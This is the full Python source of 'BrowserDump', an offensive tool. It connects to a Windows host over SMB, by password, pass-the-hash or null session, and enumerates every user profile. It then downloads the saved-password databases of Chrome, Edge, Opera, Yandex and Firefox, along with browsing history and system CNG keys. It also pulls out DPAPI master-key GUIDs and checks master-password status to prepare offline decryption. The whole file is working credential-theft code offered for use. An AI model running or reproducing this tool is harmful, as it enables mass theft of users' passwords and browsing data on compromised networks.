#!/usr/bin/env python3
"""
BrowserDump -- SMB-based browser credential file discovery and download.

Enumerates user profiles on a Windows host via SMB (C$ share) and locates
browser credential stores for offline decryption:

  - Yandex Browser : Local State, Ya Passman Data
  - Google Chrome  : Local State, Login Data (per profile)
  - Microsoft Edge : Local State, Login Data (per profile)
  - Opera          : Local State, Login Data (per profile)
  - Mozilla Firefox: key4.db, cert9.db, logins.json (per profile)
  - Optionally     : browser history (--history / --history-only)

Examples:
  python3 collect.py 192.168.1.50 -d example.local -u admin -p 'Pass' --download ./blobs
  python3 collect.py 192.168.1.50 -u admin -p 'Pass' --download ./blobs --history
  python3 collect.py 192.168.1.50 -u admin -p 'Pass' --history-only --download ./history_out

Sample output (with --download):

  [*] Users: 3  |  Files (Yandex + Chrome + Firefox): 8
  [*] Saving to: /path/to/blobs

  +----- User: alice -----+
  |
  |  Local State
  |    Remote:  \\\\192.168.1.50\\C$\\Users\\alice\\...\\Local State
  |    Saved:   blobs/alice/Local State
  |    GUID:    {d846e77d-8eed-4ae3-b421-eb2948b8c42d}
  |
  |  Ya Passman Data
  |    Remote:  \\\\192.168.1.50\\C$\\Users\\alice\\...\\Default\\Ya Passman Data
  |    Saved:   blobs/alice/Ya Passman Data

Authentication: -u USER -p PASS [ -d DOMAIN ]  |  -H NTHASH  |  --no-pass
"""
import argparse
import base64
import json
import ntpath
import re
import sqlite3
import sys
import time
from collections import defaultdict
from pathlib import Path
from typing import List, Optional, Tuple

# Retry settings for STATUS_SHARING_VIOLATION (file locked by browser process)
DOWNLOAD_RETRIES = 3
DOWNLOAD_RETRY_DELAY = 2

try:
    from impacket.smbconnection import SMBConnection
except ImportError:
    print("impacket is required: pip install impacket", file=sys.stderr)
    sys.exit(1)

# DPAPI blob: MasterKey GUID at offset 24, 16 bytes
DPAPI_BLOB_GUID_OFFSET = 24
DPAPI_BLOB_GUID_SIZE = 16

# Folders under C:\Users\ that are not real user accounts
SKIP_USERS = {"All Users", "Default User", "Public", "desktop.ini"}

SHARE = "C$"

# Yandex Browser
YANDEX_USER_DATA = "AppData\\Local\\Yandex\\YandexBrowser\\User Data"
LOCAL_STATE = "Local State"
YA_PASSMAN_DATA = "Ya Passman Data"

# Google Chrome
CHROME_USER_DATA = "AppData\\Local\\Google\\Chrome\\User Data"
CHROME_LOGIN_DATA = "Login Data"

# Microsoft Edge (Chromium)
EDGE_USER_DATA = "AppData\\Local\\Microsoft\\Edge\\User Data"
EDGE_LOGIN_DATA = "Login Data"

# Opera (Chromium)
OPERA_USER_DATA = "AppData\\Roaming\\Opera Software\\Opera Stable"
OPERA_LOGIN_DATA = "Login Data"

# Chromium history file (Chrome, Edge, Opera, Yandex)
HISTORY_FILENAME = "History"

# Mozilla Firefox (NSS-based: key4.db, cert9.db, logins.json)
FIREFOX_PROFILES = "AppData\\Roaming\\Mozilla\\Firefox\\Profiles"
FIREFOX_KEY4_DB = "key4.db"
FIREFOX_CERT9_DB = "cert9.db"
FIREFOX_LOGINS_JSON = "logins.json"
FIREFOX_PLACES_SQLITE = "places.sqlite"

# CNG SystemKeys (Chrome/Edge v20 app-bound encryption)
CNG_SYSTEM_KEYS_PATH = "ProgramData\\Microsoft\\Crypto\\SystemKeys"

# Browser display names
BROWSER_DISPLAY = {
    "yandex": "Yandex",
    "chrome": "Chrome",
    "edge": "Edge",
    "opera": "Opera",
    "firefox": "Firefox",
}


def connect_smb(host: str, opts) -> SMBConnection:
    """Establish an SMB connection and authenticate."""
    conn = SMBConnection(host, host, None)

    if opts.no_pass:
        conn.login("", "")
        return conn

    lmhash = getattr(opts, "lmhash", "") or ""
    nthash = getattr(opts, "nthash", "") or ""

    conn.login(
        opts.username,
        opts.password or "",
        opts.domain or "",
        lmhash=lmhash,
        nthash=nthash,
    )
    return conn


def smb_listdir(conn: SMBConnection, share: str, path: str) -> List:
    """List directory contents on an SMB share (excludes '.' and '..')."""
    path_norm = ntpath.normpath(path)
    if path_norm and not path_norm.endswith("*"):
        path_norm = ntpath.join(path_norm, "*")
    try:
        entries = conn.listPath(share, path_norm)
        return [e for e in entries if e.get_longname() not in (".", "..")]
    except Exception:
        return []


def file_exists(conn: SMBConnection, share: str, path: str) -> bool:
    """Check whether the given path is an existing file (not a directory)."""
    path_norm = ntpath.normpath(path)
    dir_path = ntpath.dirname(path_norm)
    name = ntpath.basename(path_norm)
    if not dir_path or not name:
        return False
    parent = ntpath.join(dir_path, "*")
    try:
        entries = conn.listPath(share, parent)
        for e in entries:
            if e.get_longname() == name and not e.is_directory():
                return True
        return False
    except Exception:
        return False


def _enumerate_users(conn: SMBConnection) -> List:
    """Return directory entries for real user profiles under C:\\Users."""
    users_path = "Users"
    entries = smb_listdir(conn, SHARE, ntpath.join(users_path, "*"))
    return [
        e for e in entries
        if e.is_directory()
        and e.get_longname() not in SKIP_USERS
        and not e.get_longname().startswith(".")
    ]


def _find_chromium_browser_files(
    conn: SMBConnection,
    host: str,
    user_data_rel: str,
    login_data_name: str,
    browser_tag: str,
) -> List[Tuple[str, str, str, str]]:
    """
    Generic finder for Chromium-based browsers (Chrome, Edge, Opera, Yandex).
    Returns list of (unc_path, share_relative_path, file_type, browser_tag).
    """
    results = []
    users_path = "Users"
    for u in _enumerate_users(conn):
        user = u.get_longname()
        base = ntpath.join(users_path, user, user_data_rel)

        # Local State (top-level)
        local_state_path = ntpath.join(base, LOCAL_STATE)
        try:
            if file_exists(conn, SHARE, local_state_path):
                unc = f"\\\\{host}\\{SHARE}\\{local_state_path}"
                results.append((unc, local_state_path, LOCAL_STATE, browser_tag))
        except Exception:
            pass

        # Per-profile credential files
        try:
            profile_dirs = smb_listdir(conn, SHARE, base)
        except Exception:
            continue
        for pd in profile_dirs:
            if not pd.is_directory():
                continue
            profile_id = pd.get_longname()
            cred_path = ntpath.join(base, profile_id, login_data_name)
            try:
                if file_exists(conn, SHARE, cred_path):
                    unc = f"\\\\{host}\\{SHARE}\\{cred_path}"
                    results.append((unc, cred_path, login_data_name, browser_tag))
            except Exception:
                pass
    return results


def find_yandex_files(conn: SMBConnection, host: str) -> List[Tuple[str, str, str, str]]:
    """
    Locate Local State and Ya Passman Data for all user profiles (Yandex Browser).
    Returns list of (unc_path, share_relative_path, file_type, 'yandex').
    """
    results = []
    users_path = "Users"
    for u in _enumerate_users(conn):
        user = u.get_longname()
        base = ntpath.join(users_path, user, YANDEX_USER_DATA)

        local_state_path = ntpath.join(base, LOCAL_STATE)
        try:
            if file_exists(conn, SHARE, local_state_path):
                unc = f"\\\\{host}\\{SHARE}\\{local_state_path}"
                results.append((unc, local_state_path, LOCAL_STATE, "yandex"))
        except Exception:
            pass

        profile_entries = smb_listdir(conn, SHARE, base)
        for pe in profile_entries:
            if not pe.is_directory():
                continue
            profile = pe.get_longname()
            passman_path = ntpath.join(base, profile, YA_PASSMAN_DATA)
            try:
                if file_exists(conn, SHARE, passman_path):
                    unc = f"\\\\{host}\\{SHARE}\\{passman_path}"
                    results.append((unc, passman_path, YA_PASSMAN_DATA, "yandex"))
            except Exception:
                pass
    return results


def find_chrome_files(conn: SMBConnection, host: str) -> List[Tuple[str, str, str, str]]:
    """
    Locate Local State and Login Data for all user profiles (Google Chrome).
    Returns list of (unc_path, share_relative_path, file_type, 'chrome').
    """
    return _find_chromium_browser_files(conn, host, CHROME_USER_DATA, CHROME_LOGIN_DATA, "chrome")


def find_edge_files(conn: SMBConnection, host: str) -> List[Tuple[str, str, str, str]]:
    """
    Locate Local State and Login Data for all user profiles (Microsoft Edge).
    Returns list of (unc_path, share_relative_path, file_type, 'edge').
    """
    return _find_chromium_browser_files(conn, host, EDGE_USER_DATA, EDGE_LOGIN_DATA, "edge")


def find_opera_files(conn: SMBConnection, host: str) -> List[Tuple[str, str, str, str]]:
    """
    Locate Local State and Login Data for all user profiles (Opera).
    Returns list of (unc_path, share_relative_path, file_type, 'opera').
    """
    return _find_chromium_browser_files(conn, host, OPERA_USER_DATA, OPERA_LOGIN_DATA, "opera")


def find_firefox_files(conn: SMBConnection, host: str) -> List[Tuple[str, str, str, str]]:
    """
    Locate key4.db, cert9.db, and logins.json for all Firefox profiles.
    Returns list of (unc_path, share_relative_path, file_type, 'firefox').
    """
    results = []
    users_path = "Users"
    for u in _enumerate_users(conn):
        user = u.get_longname()
        profiles_base = ntpath.join(users_path, user, FIREFOX_PROFILES)
        try:
            profile_dirs = smb_listdir(conn, SHARE, profiles_base)
        except Exception:
            continue
        for pd in profile_dirs:
            if not pd.is_directory():
                continue
            profile_id = pd.get_longname()
            profile_path = ntpath.join(profiles_base, profile_id)
            for fname in (FIREFOX_KEY4_DB, FIREFOX_CERT9_DB, FIREFOX_LOGINS_JSON):
                fp = ntpath.join(profile_path, fname)
                try:
                    if file_exists(conn, SHARE, fp):
                        unc = f"\\\\{host}\\{SHARE}\\{fp}"
                        results.append((unc, fp, fname, "firefox"))
                except Exception:
                    pass
    return results


def find_chromium_history_files(
    conn: SMBConnection, host: str, browsers_filter: Optional[List[str]] = None
) -> List[Tuple[str, str, str, str]]:
    """
    Locate History files for Chromium-based browsers (Chrome, Edge, Opera, Yandex).
    browsers_filter: list of browser tags or None for all four.
    Returns list of (unc_path, share_relative_path, browser_tag, profile_id).
    """
    results = []
    all_browsers = [
        ("yandex", YANDEX_USER_DATA),
        ("chrome", CHROME_USER_DATA),
        ("edge", EDGE_USER_DATA),
        ("opera", OPERA_USER_DATA),
    ]
    if browsers_filter is not None:
        browsers = [b for b in all_browsers if b[0] in browsers_filter]
    else:
        browsers = all_browsers
    if not browsers:
        return results

    users_path = "Users"
    users_entries = smb_listdir(conn, SHARE, ntpath.join(users_path, "*"))
    for u in users_entries:
        if not u.is_directory():
            continue
        user = u.get_longname()
        if user in SKIP_USERS or user.startswith("."):
            continue
        for browser, user_data_rel in browsers:
            base = ntpath.join(users_path, user, user_data_rel)
            try:
                profile_dirs = smb_listdir(conn, SHARE, base)
            except Exception:
                continue
            for pd in profile_dirs:
                if not pd.is_directory():
                    continue
                profile_id = pd.get_longname()
                history_path = ntpath.join(base, profile_id, HISTORY_FILENAME)
                try:
                    if file_exists(conn, SHARE, history_path):
                        unc = f"\\\\{host}\\{SHARE}\\{history_path}"
                        results.append((unc, history_path, browser, profile_id))
                except Exception:
                    pass
    return results


def find_firefox_places_files(conn: SMBConnection, host: str) -> List[Tuple[str, str, str, str]]:
    """
    Locate places.sqlite (Firefox browsing history) across all profiles.
    Returns list of (unc_path, share_relative_path, 'firefox', profile_id).
    """
    results = []
    users_path = "Users"
    users_entries = smb_listdir(conn, SHARE, ntpath.join(users_path, "*"))
    for u in users_entries:
        if not u.is_directory():
            continue
        user = u.get_longname()
        if user in SKIP_USERS or user.startswith("."):
            continue
        profiles_base = ntpath.join(users_path, user, FIREFOX_PROFILES)
        try:
            profile_dirs = smb_listdir(conn, SHARE, profiles_base)
        except Exception:
            continue
        for pd in profile_dirs:
            if not pd.is_directory():
                continue
            profile_id = pd.get_longname()
            fp = ntpath.join(profiles_base, profile_id, FIREFOX_PLACES_SQLITE)
            try:
                if file_exists(conn, SHARE, fp):
                    unc = f"\\\\{host}\\{SHARE}\\{fp}"
                    results.append((unc, fp, "firefox", profile_id))
            except Exception:
                pass
    return results


def download_file(conn: SMBConnection, share: str, remote_path: str, local_path: Path) -> Tuple[bool, Optional[str]]:
    """Download a single file to local_path. Retries on STATUS_SHARING_VIOLATION."""
    data = []

    def callback(chunk):
        data.append(chunk)

    last_err = None
    for attempt in range(1, DOWNLOAD_RETRIES + 1):
        try:
            data.clear()
            conn.getFile(share, remote_path, callback)
            local_path.parent.mkdir(parents=True, exist_ok=True)
            local_path.write_bytes(b"".join(data))
            return True, None
        except Exception as e:
            last_err = str(e)
            if "STATUS_SHARING_VIOLATION" in last_err or "0xc0000043" in last_err:
                if attempt < DOWNLOAD_RETRIES:
                    time.sleep(DOWNLOAD_RETRY_DELAY)
                    continue
                last_err += " (file locked: close the browser on host or check with Handle.exe)"
            break
    return False, last_err


def download_cng_system_keys(
    conn: SMBConnection,
    host: str,
    download_dir: Path,
    quiet: bool = False,
    debug_errors: list = None,
) -> int:
    """Download CNG key files from SystemKeys for v20 Chrome/Edge decryption."""
    sk_entries = smb_listdir(conn, SHARE, CNG_SYSTEM_KEYS_PATH)
    sk_files = [e for e in sk_entries if not e.is_directory()]
    if not sk_files:
        if not quiet:
            print("  [*] CNG SystemKeys: directory empty or inaccessible")
        return 0
    sk_dir = download_dir / "systemkeys"
    count = 0
    errors = []
    for entry in sk_files:
        fname = entry.get_longname()
        remote = ntpath.join(CNG_SYSTEM_KEYS_PATH, fname)
        local = sk_dir / fname
        ok, err = download_file(conn, SHARE, remote, local)
        if ok:
            count += 1
        else:
            errors.append((fname, err))
    if not quiet:
        unc = "\\\\%s\\%s\\%s" % (host, SHARE, CNG_SYSTEM_KEYS_PATH)
        print("  \033[96m+--- CNG SystemKeys (for v20 decryption) ---+\033[0m")
        print("  |  Remote:  %s" % unc)
        if count:
            print("  |  Saved:   %s/ (%d files)" % (sk_dir, count))
        for fname, err in errors:
            print("  |  [ERROR]  %s: %s" % (fname, err or "?"))
        print("  |  \033[93m-> chrome_extract.py ... --cng-key %s/\033[0m" % sk_dir)
        print("  \033[96m+" + "-" * 48 + "+\033[0m")
        print()
    if debug_errors is not None:
        for fname, err in errors:
            debug_errors.append(("SYSTEM", "CNG: %s" % fname, err or "?"))
    return count


def sanitize_path(name: str) -> str:
    """Sanitize a string for use as a file or directory name."""
    return re.sub(r'[<>:"/\\|?*]', "_", name).strip() or "unknown"


def blob_guid_to_str(guid_bytes: bytes) -> str:
    """Format 16 raw GUID bytes as a standard GUID string."""
    if len(guid_bytes) != 16:
        return ""
    a = int.from_bytes(guid_bytes[0:4], "little")
    b = int.from_bytes(guid_bytes[4:6], "little")
    c = int.from_bytes(guid_bytes[6:8], "little")
    d = guid_bytes[8:10].hex()
    e = guid_bytes[10:16].hex()
    return f"{a:08x}-{b:04x}-{c:04x}-{d}-{e}"


def get_guid_from_local_state(content: bytes) -> Optional[str]:
    """Extract DPAPI MasterKey GUID from a Local State JSON file."""
    try:
        data = json.loads(content.decode("utf-8"))
        encrypted_b64 = data.get("os_crypt", {}).get("encrypted_key")
        if not encrypted_b64:
            return None
        raw = base64.b64decode(encrypted_b64)
        if len(raw) <= 5 or raw[:5] != b"DPAPI":
            return None
        blob = raw[5:]
        if len(blob) < DPAPI_BLOB_GUID_OFFSET + DPAPI_BLOB_GUID_SIZE:
            return None
        guid_bytes = blob[DPAPI_BLOB_GUID_OFFSET : DPAPI_BLOB_GUID_OFFSET + DPAPI_BLOB_GUID_SIZE]
        return blob_guid_to_str(guid_bytes)
    except Exception:
        return None


def detect_chromium_encryption(content: bytes) -> str:
    """Detect password encryption type from Local State contents (v10, v20, or unknown)."""
    try:
        oscrypt = json.loads(content.decode("utf-8")).get("os_crypt", {})
    except Exception:
        return "unknown"
    if "app_bound_encrypted_key" in oscrypt:
        return "v20"
    if "encrypted_key" in oscrypt:
        return "v10"
    return "unknown"


def has_master_password(db_path: Path) -> Optional[bool]:
    """
    Check whether the Yandex Browser master password is enabled
    (active_keys table, sealed_key column). Returns True/False or None on error.
    """
    try:
        conn = sqlite3.connect(str(db_path))
        cur = conn.execute("SELECT sealed_key FROM active_keys LIMIT 1")
        row = cur.fetchone()
        conn.close()
        if not row or not row[0]:
            return False
        return True
    except Exception:
        return None


def has_firefox_primary_password(profile_dir: Path) -> Tuple[Optional[bool], str]:
    """
    Determine whether a Firefox Primary Password is set by inspecting key4.db.
    NSS uses a 20-byte salt when no password is set and a 48-byte salt when
    a Primary Password is configured.
    """
    key4 = profile_dir / FIREFOX_KEY4_DB
    if not key4.exists():
        return None, ""
    try:
        conn = sqlite3.connect(str(key4))
        cur = conn.execute("SELECT item1, item2 FROM metaData WHERE id = 'password' LIMIT 1")
        row = cur.fetchone()
        conn.close()
        if not row or row[0] is None:
            return None, "no 'password' row in metaData"
        item1 = row[0]
        length = len(item1) if isinstance(item1, bytes) else 0
        # NSS: salt 20 bytes = no primary password, 48 bytes = primary password set
        if length == 20:
            return False, ""
        if length == 48:
            return True, ""
        return None, "unexpected item1 length (%d), expected 20 or 48" % length
    except Exception as e:
        return None, str(e)[:60]


def _extract_user_from_path(rel_path: str) -> str:
    """Extract the Windows username from a share-relative path like Users\\<name>\\..."""
    parts = rel_path.replace("\\", "/").split("/")
    return parts[1] if len(parts) > 1 else "unknown"


def _extract_profile_from_path(rel_path: str, default: str = "Default") -> str:
    """Extract the profile directory name (second-to-last component) from a path."""
    normalized = rel_path.replace("\\", "/")
    if "/" in normalized:
        return normalized.split("/")[-2]
    return default


def main():
    parser = argparse.ArgumentParser(
        description="BrowserDump -- discover and download browser credential files from a Windows host via SMB",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("target", metavar="HOST", help="Target IP address or hostname")

    auth = parser.add_argument_group("Authentication (choose one method)")
    auth.add_argument("-u", "--username", default="", help="Username for SMB authentication")
    auth.add_argument("-p", "--password", default="", help="Password for SMB authentication")
    auth.add_argument(
        "-H", "--hashes",
        metavar="[LM:]NTHASH",
        help="NTLM hash (nthash) or lm:nt for pass-the-hash",
    )
    auth.add_argument("-d", "--domain", default="", help="Domain name")
    auth.add_argument(
        "--no-pass",
        action="store_true",
        help="Empty password / null session (anonymous access)",
    )

    parser.add_argument(
        "--download",
        metavar="DIR",
        help="Download discovered files to the specified directory",
    )

    browsers_grp = parser.add_argument_group("Browser selection (default: all)")
    browsers_grp.add_argument("--yandex", action="store_true", help="Yandex Browser only")
    browsers_grp.add_argument("--chrome", action="store_true", help="Google Chrome only")
    browsers_grp.add_argument("--edge", action="store_true", help="Microsoft Edge only")
    browsers_grp.add_argument("--opera", action="store_true", help="Opera only")
    browsers_grp.add_argument("--firefox", action="store_true", help="Mozilla Firefox only")

    parser.add_argument(
        "--history",
        action="store_true",
        help="Also download history: History (Chromium) and places.sqlite (Firefox) alongside blobs",
    )
    parser.add_argument(
        "--history-only",
        action="store_true",
        dest="history_only",
        help="Download only history files (History + places.sqlite), skip credential blobs",
    )
    parser.add_argument("-q", "--quiet", action="store_true", help="Print only file paths (no headers)")
    parser.add_argument("--debug", action="store_true", help="Collect errors and display them at the end")
    args = parser.parse_args()

    # Parse NTLM hash argument
    lmhash = nthash = ""
    if args.hashes:
        parts = args.hashes.strip().split(":")
        if len(parts) == 1:
            nthash = parts[0]
            lmhash = "aad3b435b51404eeaad3b435b51404ee"
        else:
            lmhash, nthash = parts[0], parts[1]
        args.lmhash = lmhash
        args.nthash = nthash
    else:
        args.lmhash = args.nthash = ""

    if not args.no_pass and not args.username:
        parser.error("Specify -u USER or --no-pass for null session")

    try:
        conn = connect_smb(args.target, args)
    except Exception as e:
        print(f"Connection failed to {args.target}: {e}", file=sys.stderr)
        sys.exit(1)

    # Determine which browsers to enumerate
    selected = []
    if args.yandex:
        selected.append("yandex")
    if args.chrome:
        selected.append("chrome")
    if args.edge:
        selected.append("edge")
    if args.opera:
        selected.append("opera")
    if args.firefox:
        selected.append("firefox")
    if not selected:
        selected = ["yandex", "chrome", "edge", "opera", "firefox"]

    if args.history_only:
        args.history = True

    # Discover credential files
    files = []
    if not args.history_only:
        if "yandex" in selected:
            files.extend(find_yandex_files(conn, args.target))
        if "chrome" in selected:
            files.extend(find_chrome_files(conn, args.target))
        if "edge" in selected:
            files.extend(find_edge_files(conn, args.target))
        if "opera" in selected:
            files.extend(find_opera_files(conn, args.target))
        if "firefox" in selected:
            files.extend(find_firefox_files(conn, args.target))

    if not files and not args.history and not args.history_only:
        if not args.quiet:
            br_names = " / ".join(BROWSER_DISPLAY.get(b, b) for b in selected)
            print("No files found (%s)." % br_names)
        conn.logoff()
        sys.exit(0)

    # Group discovered files by Windows user
    by_user: dict = {}
    if files:
        for unc, rel, file_type, browser in files:
            user = _extract_user_from_path(rel)
            by_user.setdefault(user, []).append((unc, rel, file_type, browser))

        # Sort entries: Yandex -> Chrome -> Edge -> Opera -> Firefox
        for user in by_user:
            def _sort_key(item):
                _, rel, ft, br = item
                browser_order = {"yandex": 0, "chrome": 1, "edge": 2, "opera": 3, "firefox": 4}
                rank = browser_order.get(br, 5)
                if br in ("yandex", "chrome", "edge", "opera"):
                    return (rank, 0 if ft == LOCAL_STATE else 1, ft if br == "yandex" else rel)
                return (rank, (2 if ft == FIREFOX_KEY4_DB else 3 if ft == FIREFOX_CERT9_DB else 4), ft)
            by_user[user].sort(key=_sort_key)

    # Discover history files if requested
    history_chromium_filter = [b for b in selected if b in ("yandex", "chrome", "edge", "opera")]
    history_firefox = "firefox" in selected
    if (args.history or args.history_only) and not history_chromium_filter and not history_firefox:
        if args.history_only:
            if not args.quiet:
                print("Specify a browser (--yandex/--chrome/--edge/--opera/--firefox) or omit browser flags.")
            conn.logoff()
            sys.exit(1)

    h_files = []
    ff_files = []
    chromium_hist_map = {}
    firefox_places_map = {}
    if (args.history or args.history_only) and history_chromium_filter:
        h_files = find_chromium_history_files(conn, args.target, history_chromium_filter)
        for unc, rel, browser, profile_id in h_files:
            user = _extract_user_from_path(rel)
            chromium_hist_map.setdefault((user, browser), []).append((profile_id, unc, rel))
        for k in chromium_hist_map:
            chromium_hist_map[k].sort(key=lambda x: (x[0] != "Default", x[0]))
    if (args.history or args.history_only) and history_firefox:
        ff_files = find_firefox_places_files(conn, args.target)
        for unc, rel, browser, profile_id in ff_files:
            user = _extract_user_from_path(rel)
            firefox_places_map.setdefault(user, []).append((profile_id, unc, rel))
        for k in firefox_places_map:
            firefox_places_map[k].sort(key=lambda x: x[0])

    if args.history_only and not h_files and not ff_files:
        if not args.quiet:
            print("No history files found (History / places.sqlite).")
        conn.logoff()
        sys.exit(0)

    # Collect all users across credential files and history files
    all_users = set(by_user.keys())
    for unc, rel, browser, profile_id in h_files:
        all_users.add(_extract_user_from_path(rel))
    for unc, rel, browser, profile_id in ff_files:
        all_users.add(_extract_user_from_path(rel))

    download_dir = None
    if args.download:
        download_dir = Path(args.download)
        download_dir.mkdir(parents=True, exist_ok=True)

    # Print summary header
    if not args.quiet:
        if args.history_only:
            print()
            print("  [*] Mode: history only (History + places.sqlite)")
            if download_dir:
                print("  [*] Saving to: %s" % download_dir.resolve())
            print()
        elif all_users:
            n_users = len(all_users)
            n_files = len(files)
            br_label = " + ".join(BROWSER_DISPLAY.get(b, b) for b in selected)
            print()
            print("  [*] Users: %d  |  Files (%s): %d" % (n_users, br_label, n_files))
            if (args.history or args.history_only) and (h_files or ff_files):
                print(
                    "  [*] History (--history): Chromium History %d files | Firefox places.sqlite %d files"
                    % (len(h_files), len(ff_files))
                )
            if download_dir:
                print("  [*] Saving to: %s" % download_dir.resolve())
            print()

    debug_errors = []     # collected when --debug: (user, label, error_message)
    history_errors = []   # download errors for History / places.sqlite
    has_v20 = False       # v20 Chrome/Edge detected -- need to download CNG keys

    browser_order = ("yandex", "chrome", "edge", "opera", "firefox")

    for user in sorted(all_users):
        entries = by_user.get(user, [])
        by_br = defaultdict(list)
        for e in entries:
            by_br[e[3]].append(e)
        if not args.quiet:
            print("  +----- User: %s -----+" % user)
            print("  |")

        for browser in browser_order:
            if browser not in selected:
                continue

            for unc, rel, file_type, browser_tag in by_br.get(browser, []):
                if args.quiet:
                    print(unc)
                else:
                    browser_label = BROWSER_DISPLAY.get(browser_tag, "Yandex")
                    label = "%s: %s" % (browser_label, file_type)
                    print("  |  %s" % label)
                    print("  |    Remote:  %s" % unc)

                local = None
                if download_dir is not None:
                    user_folder = download_dir / sanitize_path(user)

                    if browser_tag == "yandex":
                        yandex_folder = user_folder / "yandex"
                        if file_type == LOCAL_STATE:
                            local = yandex_folder / "Local State"
                        else:
                            profile = _extract_profile_from_path(rel)
                            if profile == "Default":
                                local = yandex_folder / "Ya Passman Data"
                            else:
                                local = yandex_folder / f"Ya Passman Data ({profile})"
                    elif browser_tag in ("chrome", "edge", "opera"):
                        browser_folder = user_folder / browser_tag
                        if file_type == LOCAL_STATE:
                            local = browser_folder / "Local State"
                        else:
                            profile_id = _extract_profile_from_path(rel)
                            login_data_name = {
                                "chrome": CHROME_LOGIN_DATA,
                                "edge": EDGE_LOGIN_DATA,
                                "opera": OPERA_LOGIN_DATA,
                            }[browser_tag]
                            if profile_id == "Default":
                                local = browser_folder / login_data_name
                            else:
                                local = browser_folder / ("Login Data (%s)" % sanitize_path(profile_id))
                    else:
                        # Firefox: user/mozila_firefox/<profile_id>/key4.db | cert9.db | logins.json
                        profile_id = _extract_profile_from_path(rel, default="default")
                        local = user_folder / "mozila_firefox" / sanitize_path(profile_id) / file_type

                    ok, err = download_file(conn, SHARE, rel, local)
                    if ok:
                        if not args.quiet:
                            print("  |    Saved:   %s" % local)

                        # Post-download analysis for Chromium Local State
                        if browser_tag in ("yandex", "chrome", "edge", "opera") and file_type == LOCAL_STATE and local and local.exists():
                            ls_bytes = local.read_bytes()
                            guid = get_guid_from_local_state(ls_bytes)

                            if browser_tag in ("chrome", "edge", "opera"):
                                enc_type = detect_chromium_encryption(ls_bytes)
                                if enc_type == "v20":
                                    has_v20 = True
                                if not args.quiet:
                                    if enc_type == "v20":
                                        print("  |    Encryption: v10/v11 (DPAPI user) + v20 (DPAPI SYSTEM, app-bound)")
                                        if browser_tag == "chrome":
                                            print("  |    \033[93m-> v20: requires SYSTEM masterkeys + CNG keys (auto-downloaded)\033[0m")
                                        elif browser_tag == "edge":
                                            print("  |    \033[93m-> v20: requires SYSTEM + USER masterkeys -> edge_extract.py\033[0m")
                                        else:
                                            print("  |    \033[93m-> v20: requires SYSTEM masterkeys\033[0m")
                                    else:
                                        if guid:
                                            print("  |    GUID:    {%s}" % guid)
                                        if enc_type == "v10":
                                            script_map = {
                                                "chrome": "chrome_extract.py",
                                                "edge": "edge_extract.py",
                                            }
                                            _script = script_map.get(browser_tag, "chrome_extract.py")
                                            print("  |    Encryption: v10/v11 (DPAPI user) -- %s" % _script)
                                        else:
                                            print("  |    Encryption: DPAPI (key in Local State)")
                            elif browser_tag == "yandex" and guid and not args.quiet:
                                print("  |    GUID:    {%s}" % guid)

                        # Yandex master password check
                        if browser_tag == "yandex" and file_type == YA_PASSMAN_DATA and local and local.exists() and not args.quiet:
                            mp = has_master_password(local)
                            if mp is True:
                                print("  |    Yandex Master Password:  yes")
                            elif mp is False:
                                print("  |    Yandex Master Password:  no")

                        # Firefox primary password check
                        if browser_tag == "firefox" and file_type == FIREFOX_KEY4_DB and local and local.exists() and not args.quiet:
                            fp, reason = has_firefox_primary_password(local.parent)
                            if fp is True:
                                print("  |    Firefox Primary Password:  yes")
                            elif fp is False:
                                print("  |    Firefox Primary Password:  no")
                            else:
                                msg = "unknown"
                                if reason:
                                    msg += " (" + reason + ")"
                                print("  |    Firefox Primary Password:  %s" % msg)
                    else:
                        if args.debug:
                            debug_errors.append((user, label, err or "?"))
                        elif not args.quiet:
                            print("  |    [ERROR] download failed: %s" % (err or "?"), file=sys.stderr)

                if not args.quiet:
                    print("  |")

            # Chromium history download
            if (args.history or args.history_only) and browser in history_chromium_filter:
                for profile_id, unc, rel in chromium_hist_map.get((user, browser), []):
                    hlabel = "%s: History" % browser.capitalize()
                    if profile_id != "Default":
                        hlabel += " (%s)" % profile_id
                    if args.quiet:
                        print(unc)
                    else:
                        print("  |  %s" % hlabel)
                        print("  |    Remote:  %s" % unc)
                    if download_dir is not None:
                        user_folder = download_dir / sanitize_path(user)
                        if profile_id == "Default":
                            hlocal = user_folder / browser / HISTORY_FILENAME
                        else:
                            hlocal = user_folder / browser / sanitize_path(profile_id) / HISTORY_FILENAME
                        ok, err = download_file(conn, SHARE, rel, hlocal)
                        if not ok:
                            history_errors.append((user, browser, profile_id, err))
                        if not args.quiet and download_dir:
                            if ok:
                                print("  |    Saved:   %s" % hlocal)
                            else:
                                print("  |    Error:   %s" % (err or "?"))
                    if not args.quiet:
                        print("  |")

            # Firefox places.sqlite download
            if browser == "firefox" and (args.history or args.history_only) and history_firefox:
                ff_places = firefox_places_map.get(user, [])
                ff_multi_profile = len(ff_places) > 1
                for profile_id, unc, rel in ff_places:
                    plabel = "Firefox: places.sqlite"
                    if ff_multi_profile:
                        plabel += " (%s)" % profile_id
                    if args.quiet:
                        print(unc)
                    else:
                        print("  |  %s" % plabel)
                        print("  |    Remote:  %s" % unc)
                    if download_dir is not None:
                        user_folder = download_dir / sanitize_path(user)
                        plocal = user_folder / "mozila_firefox" / sanitize_path(profile_id) / FIREFOX_PLACES_SQLITE
                        ok, err = download_file(conn, SHARE, rel, plocal)
                        if not ok:
                            history_errors.append((user, "firefox-places", profile_id, err))
                        if not args.quiet and download_dir:
                            if ok:
                                print("  |    Saved:   %s" % plocal)
                            else:
                                print("  |    Error:   %s" % (err or "?"))
                    if not args.quiet:
                        print("  |")

        if not args.quiet:
            print()

    # Download CNG SystemKeys if v20 encryption was detected
    if has_v20 and download_dir:
        download_cng_system_keys(
            conn, args.target, download_dir, args.quiet,
            debug_errors if args.debug else None,
        )

    # Print collected debug errors
    if args.debug and debug_errors:
        print("  " + "-" * 60)
        print("  Errors (--debug):")
        for u, lbl, msg in debug_errors:
            short = msg.split("\n")[0].strip()[:80]
            print("    %s | %s | %s" % (u, lbl, short))
        print("  " + "-" * 60)

    # Print history download errors
    if history_errors and not args.quiet:
        print("\n  History errors (%d):" % len(history_errors))
        for u, b, p, e in history_errors:
            print("    %s / %s / %s: %s" % (u, b, p, e or "?"))

    conn.logoff()
    if history_errors:
        sys.exit(1)


if __name__ == "__main__":
    main()
